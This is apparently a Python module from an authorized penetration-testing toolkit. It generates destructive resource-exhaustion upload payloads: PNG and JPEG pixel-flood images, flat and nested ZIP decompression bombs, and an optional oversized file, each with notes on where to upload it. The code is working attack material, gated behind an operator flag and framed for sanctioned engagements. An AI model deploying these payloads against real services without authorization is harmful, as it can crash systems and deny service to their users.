"""Resource-exhaustion artifacts, with the blast radius set by the operator.

These are the only artifacts that can take a target down rather than just
prove a bug, so they are ``destructive``: off unless the profile allows it and
authorization was confirmed. The *effect* size is always explicit
(``--bomb-size``), because "how big" is an engagement decision, not a default.

Note the asymmetry that makes these cheap to carry: a decompression bomb and a
pixel flood are both tiny on disk. What is large is what the target allocates
when it opens them. The one artifact that genuinely needs bytes on disk, the
plain oversized upload, is opt-in via ``--oversize`` and writes nothing unless
asked.

Reference: CWE-409 / CWE-400, and the DoS part of the HTB "Limited File
Uploads" section.
"""
from __future__ import annotations

import io
import math
import struct
import zipfile
import zlib

from ..core import register, Context, Artifact

PNG_SIG = b"\x89PNG\r\n\x1a\n"
JPEG_MAX_DIM = 0xFFFF


def _chunk(kind: bytes, data: bytes) -> bytes:
    return (struct.pack(">I", len(data)) + kind + data
            + struct.pack(">I", zlib.crc32(kind + data) & 0xFFFFFFFF))


def _png_pixel_flood(pixels: int) -> tuple[bytes, int, int]:
    """Tiny PNG whose IHDR declares a huge canvas."""
    side = max(1, min(int(math.isqrt(max(pixels, 1))), 0x7FFFFFFF))
    ihdr = struct.pack(">IIBBBBB", side, side, 8, 6, 0, 0, 0)
    idat = zlib.compress(b"\x00" * 16)
    data = PNG_SIG + _chunk(b"IHDR", ihdr) + _chunk(b"IDAT", idat) + _chunk(b"IEND", b"")
    return data, side, side


def _jpeg_pixel_flood() -> tuple[bytes, int, int]:
    """Tiny JPEG whose SOF0 declares the largest canvas the format allows."""
    soi = b"\xff\xd8"
    app0 = b"\xff\xe0\x00\x10JFIF\x00\x01\x01\x00\x00\x01\x00\x01\x00\x00"
    # SOF0: length, precision, height, width, components
    sof = (b"\xff\xc0" + struct.pack(">HBHHB", 17, 8, JPEG_MAX_DIM, JPEG_MAX_DIM, 3)
           + b"\x01\x11\x00\x02\x11\x01\x03\x11\x01")
    eoi = b"\xff\xd9"
    return soi + app0 + sof + eoi, JPEG_MAX_DIM, JPEG_MAX_DIM


def _zip_bomb(total: int) -> tuple[bytes, int, int]:
    """Flat bomb: N entries of highly compressible data, N chosen for `total`."""
    per_entry = 8 << 20                       # 8 MiB of zeros per entry
    entries = max(1, min(math.ceil(total / per_entry), 512))
    buf = io.BytesIO()
    zeros = b"\x00" * per_entry
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED, compresslevel=9) as z:
        for i in range(entries):
            z.writestr(f"bomb/{i:04d}.bin", zeros)
    return buf.getvalue(), entries, entries * per_entry


def _nested_zip_bomb(depth: int, inner: int) -> bytes:
    """Recursive bomb: each layer holds copies of the layer below."""
    data = io.BytesIO()
    with zipfile.ZipFile(data, "w", zipfile.ZIP_DEFLATED, compresslevel=9) as z:
        z.writestr("payload.bin", b"\x00" * (4 << 20))
    blob = data.getvalue()
    for level in range(depth):
        nxt = io.BytesIO()
        with zipfile.ZipFile(nxt, "w", zipfile.ZIP_DEFLATED, compresslevel=9) as z:
            for i in range(inner):
                z.writestr(f"L{level}_{i}.zip", blob)
        blob = nxt.getvalue()
    return blob


def _human(n: int) -> str:
    for unit in ("B", "KiB", "MiB", "GiB", "TiB", "PiB"):
        if n < 1024 or unit == "PiB":
            return f"{n:.0f} {unit}" if unit == "B" else f"{n:.1f} {unit}"
        n /= 1024.0
    return f"{n} B"


@register("pixel-flood", category="dos", risk="destructive",
          description="Tiny image declaring a huge canvas; decoder allocates it.",
          reference="CWE-400")
def pixel_flood(ctx: Context):
    # bomb_size is the memory we want the decoder to try to allocate.
    pixels = max(1, ctx.bomb_size // 4)       # 4 bytes per RGBA pixel

    png, w, h = _png_pixel_flood(pixels)
    yield Artifact(
        relpath="dos/pixel_flood.png", data=png,
        technique="pixel-flood", category="dos", risk="destructive",
        description=f"PNG declaring {w}x{h} ({_human(w * h * 4)} once decoded) "
                    f"in {_human(len(png))} on disk.",
        usage="Upload where images are resized or thumbnailed. Expect memory "
              "pressure on the worker -- confirm the engagement allows it.",
        reference="CWE-400",
    )

    jpg, w, h = _jpeg_pixel_flood()
    yield Artifact(
        relpath="dos/pixel_flood.jpg", data=jpg,
        technique="pixel-flood", category="dos", risk="destructive",
        description=f"JPEG declaring {w}x{h} ({_human(w * h * 3)} once decoded) "
                    f"in {_human(len(jpg))} on disk.",
        usage="Same sink as the PNG; some stacks only sniff one of the two.",
        reference="CWE-400",
    )


@register("decompression-bomb", category="dos", risk="destructive",
          description="ZIP archives that expand to the configured size.",
          reference="CWE-409")
def decompression_bomb(ctx: Context):
    flat, entries, expanded = _zip_bomb(ctx.bomb_size)
    yield Artifact(
        relpath="dos/bomb_flat.zip", data=flat,
        technique="decompression-bomb", category="dos", risk="destructive",
        description=f"{entries} entries expanding to {_human(expanded)} "
                    f"from {_human(len(flat))}.",
        usage="Upload where archives are extracted or scanned.",
        reference="CWE-409",
    )

    nested = _nested_zip_bomb(depth=2, inner=8)
    yield Artifact(
        relpath="dos/bomb_nested.zip", data=nested,
        technique="decompression-bomb", category="dos", risk="destructive",
        description=f"Recursive bomb ({_human(len(nested))} on disk) for "
                    f"extractors that unpack nested archives.",
        usage="Only bites when the target recurses into inner archives.",
        reference="CWE-409",
    )


@register("oversized-upload", category="dos", risk="destructive",
          description="A plain very large file; opt-in via --oversize.",
          reference="CWE-400")
def oversized_upload(ctx: Context):
    size = getattr(ctx, "oversize", 0) or 0
    if size <= 0:
        return                                  # never written unless asked
    block = b"\x00" * (1 << 20)
    whole, rest = divmod(size, 1 << 20)
    data = block * whole + block[:rest]
    yield Artifact(
        relpath="dos/oversized.bin", data=data,
        technique="oversized-upload", category="dos", risk="destructive",
        description=f"{_human(size)} of zeros, written to disk as requested.",
        usage="Tests missing size limits. This one really is this big locally.",
        reference="CWE-400",
    )
